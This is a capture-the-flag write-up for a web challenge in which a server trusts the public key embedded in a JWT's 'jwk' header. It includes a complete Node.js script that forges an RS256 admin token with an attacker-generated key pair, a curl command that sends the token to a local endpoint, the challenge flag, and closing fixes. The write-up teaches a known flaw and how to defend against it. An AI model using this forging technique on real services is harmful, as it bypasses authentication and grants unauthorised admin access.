# Write-up — 06 · JWT (JWK key injection)

**Category:** Web — JWT
**Flag:** `CLOG{JWT_1s_s0_mUch_fUn_r1gHt_??}`

## Recon

The server sets an `accessToken` cookie, a JWT signed with **RS256**. The target
endpoint is `/administrator`. The legitimate token has a masked `sub` and
`b64token` (`xxxxxxxxx`).

A hint sits in `notes/`: the admin pastes their code and mentions

```js
const adminToken = "mY_p3rS0n4l_t0k3N_f0r_mY_0Wn_JwT"
const adminTokenEncoded = Buffer.from(adminToken).toString('base64');
```

So the server expects `b64token === base64("mY_p3rS0n4l_t0k3N_f0r_mY_0Wn_JwT")`
and `sub === 'administrator'`.

## Vulnerability — the verification key comes from the token itself

On verification, the server rebuilds the public key **from the token's `jwk`
header** and then verifies the signature with that key:

```js
const decodedHeader = jwt.decode(accessToken, { complete: true }).header;
const key = new NodeRSA();
key.importKey({
  n: Buffer.from(decodedHeader.jwk.n, 'base64'),
  e: Buffer.from(decodedHeader.jwk.e, 'base64')
}, 'components-public');
const publicKey = key.exportKey('pkcs8-public-pem');
const decodedToken = jwt.verify(accessToken, publicKey);
```

The public key used to validate the signature is the one **supplied by the
attacker** in the header. So you can sign a token with your own key pair and
embed the matching public key in the `jwk`. The signature will be "valid" since
it is verified against your own key.

## Exploitation

```js
const jwt = require('jsonwebtoken');
const crypto = require('crypto');
const pemToJwk = require('pem-jwk').pem2jwk;

const { publicKey, privateKey } = crypto.generateKeyPairSync('rsa', {
  modulusLength: 2048,
  publicKeyEncoding: { type: 'spki', format: 'pem' },
  privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
});

const jwk = pemToJwk(publicKey);
jwk.kid = '0123456789';

const b64token = Buffer.from('mY_p3rS0n4l_t0k3N_f0r_mY_0Wn_JwT').toString('base64');

const forged = jwt.sign(
  { sub: 'administrator', b64token },
  privateKey,
  { algorithm: 'RS256', header: { alg: 'RS256', typ: 'JWT', kid: '0123456789', jwk } }
);

console.log(forged);
```

Send this token as the `accessToken` cookie:

```bash
curl http://localhost:3000/administrator --cookie "accessToken=<FORGED>"
```

The admin page returns the flag.

**Flag:** `CLOG{JWT_1s_s0_mUch_fUn_r1gHt_??}`

## Fixes

- **Never** verify a JWT with a key taken from the token (`jwk`, `jku`, `x5c`).
  The verification key must be fixed on the server side.
- Pin the expected algorithm and the known public key in `jwt.verify`.
